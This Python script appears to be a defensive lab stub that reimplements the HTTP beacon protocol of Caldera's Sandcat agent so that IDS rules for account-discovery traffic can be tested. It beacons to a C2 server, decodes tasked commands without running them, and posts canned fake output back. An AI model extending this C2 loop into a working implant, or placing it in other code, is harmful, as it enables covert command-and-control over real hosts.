#!/usr/bin/env python3
# Caldera Sandcat agent REIMPLEMENTATION (defensive lab stub, from the US26 batch-3 G1 caldera-http lab).
# Reproduces the Sandcat HTTP contact: it builds the agent profile, POSTs base64(JSON) to {server}/beacon
# with Caldera's DEFAULT User-Agent, receives the base64(JSON) tasking, decodes the base64 account-discovery
# command and returns an INERT canned domain-account list (no real net call, no host enumeration), then POSTs
# base64(JSON) results back to /beacon. NOT the real agent; reproduces only the documented wire markers so
# IDS rules for ATT&CK T1087.002 over HTTP can be tested.
# Upstream: mitre/sandcat gocat/sandcat.go @1a688193ede137bb62d99084823fefd06d7f3e7d (defaults: group "red",
#   c2 "HTTP", userAgent "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko)
#   Chrome/60.0.3112.113 Safari/537.36", line 26) and gocat/contact/api.go (API_BEACON = "/beacon", line 20).
# NOTE (generator fix, issue #79): the batch-3 g3-http-c2 caldera payloads sent "Go-http-client/1.1" (Go's
#   default UA, i.e. the header was never set). The real Sandcat sets the Chrome/60 User-Agent above
#   (sandcat.go line 26); this reimplementation sends it, and the fidelity entry asserts it.
import base64, json, sys, time, urllib.request

SERVER = sys.argv[1] if len(sys.argv) > 1 else "http://198.51.100.34:8888"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/60.0.3112.113 Safari/537.36"
PAW = "lab0a1"

# Inert canned result for the net-user-domain ability: a fake, non-routable domain account list.
FAKE_NET_USER_DOMAIN = ("\r\nUser accounts for \\\\DC.LAB.TEST\r\n\r\n"
  "Administrator            Guest                    krbtgt\r\n"
  "labuser                  svc-backup               helpdesk\r\n"
  "The command completed successfully.\r\n")

def profile(results=None):
    p = {"paw": PAW, "server": SERVER, "group": "red", "host": "WIN-LAB01",
         "username": "LAB\\labuser", "architecture": "amd64", "platform": "windows",
         "location": "C:\\Users\\Public\\sandcat.exe", "pid": 4242, "ppid": 500,
         "executors": ["cmd", "psh"], "privilege": "Elevated", "exe_name": "sandcat.exe",
         "host_ip_addrs": ["198.51.100.35"], "contact": "HTTP", "proxy_receivers": {},
         "deadman_enabled": False, "upstream_dest": SERVER}
    if results is not None: p["results"] = results
    return p

def beacon(prof):
    data = base64.b64encode(json.dumps(prof).encode())
    req = urllib.request.Request(SERVER + "/beacon", data=data, method="POST")
    req.add_header("User-Agent", UA)
    req.add_header("Content-Type", "application/octet-stream")
    with urllib.request.urlopen(req, timeout=10) as r:
        return json.loads(base64.b64decode(r.read()))

def main():
    time.sleep(2)
    print("[sandcat] beaconing to", SERVER + "/beacon", "as group red", flush=True)
    for i in range(4):
        resp = beacon(profile())
        instrs = json.loads(resp.get("instructions", "[]"))
        print("[sandcat] beacon", i, "-> instructions:", len(instrs), flush=True)
        for ins in instrs:
            cmd = base64.b64decode(ins["command"]).decode(errors="replace")
            print("[sandcat] tasked command:", cmd, flush=True)
            out = FAKE_NET_USER_DOMAIN if "net user" in cmd else "(no output)"
            result = {"id": ins["id"], "output": base64.b64encode(out.encode()).decode(), "status": 0, "pid": 4243}
            beacon(profile(results=[result]))
            print("[sandcat] returned", len(out), "bytes of inert discovery output", flush=True)
        time.sleep(0.4)
    print("[sandcat] done", flush=True)

if __name__ == "__main__":
    try: main()
    except Exception as e: print("[sandcat] error:", repr(e)); sys.exit(0)
